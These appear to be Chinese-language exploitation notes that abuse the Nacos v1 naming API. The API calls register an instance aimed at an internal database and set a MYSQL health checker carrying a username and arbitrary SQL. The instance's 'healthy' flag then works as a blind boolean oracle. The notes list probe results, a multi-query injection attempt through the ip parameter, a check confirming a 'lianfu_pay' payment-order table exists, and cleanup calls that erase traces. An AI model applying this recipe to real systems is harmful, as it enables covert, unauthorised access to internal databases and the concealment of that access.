# 探针构造（Nacos v1 API，perl IO::Socket 或 curl）
POST /nacos/v1/ns/instance?serviceName=artx_x&ip=10.6.142.35&port=9030&ephemeral=false&clusterName=DEFAULT   -> ok
PUT  /nacos/v1/ns/cluster?serviceName=artx_x&clusterName=DEFAULT&checkPort=9030&useInstancePort4Check=true&healthChecker=<urlencode JSON {"type":"MYSQL","user":"historyUser","pwd":"<pwd>","cmd":"<SQL>"}>  -> ok
# 等 ≥30s 后读
GET  /nacos/v1/ns/catalog/instances?serviceName=artx_x&clusterName=DEFAULT&pageNo=1&pageSize=10  -> healthy 布尔
# 清理（必须两步，回读无残留）
DELETE /nacos/v1/ns/instance?serviceName=artx_x&ip=10.6.142.35&port=9030&ephemeral=false&clusterName=DEFAULT
DELETE /nacos/v1/ns/service?serviceName=artx_x&groupName=DEFAULT_GROUP&namespaceId=public

# 判据（每探针新 service 名，注册后 ≥30s 首读；首检前 healthy 默认 true）
select 1                                                  -> true
select * from <不存在的库表>                               -> false
SELECT CASE WHEN 1=1 THEN 1 ELSE REGEXP_REPLACE('a','(','') END -> true
SELECT CASE WHEN 1=0 THEN 1 ELSE REGEXP_REPLACE('a','(','') END -> false
SET query_timeout=60                                      -> false  ← 非查询语句被拒
CREATE CATALOG artx_x PROPERTIES(...)                      -> false  ← DDL 被拒
SELECT 1; CREATE CATALOG artx_x PROPERTIES(...)  (ip 注入 ?allowMultiQueries=true) -> false
SHOW CREATE CATALOG internal                               -> true   ← 查询通道正常
SHOW CREATE CATALOG artx_x                                 -> false  ← 对象确未创建
SELECT CASE WHEN (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='lianfu_pay' AND table_name='pay_order')>0 THEN 1 ELSE 2 END -> true
SELECT CASE WHEN (SELECT COUNT(*) FROM information_schema.catalogs)>0 THEN 1 ELSE 2 END -> false ← catalogs 视图不可用

# 安全分支 CASE（不依赖 error 原语）可作布尔 oracle：
#   SELECT CASE WHEN <cond> THEN 1 ELSE 2 END
# 注意：ELSE REGEXP_REPLACE('a','(','') 的错误原语只在常量条件上验证过，
#       数据型条件下是否被规划期常量折叠未验证，不要默认可用。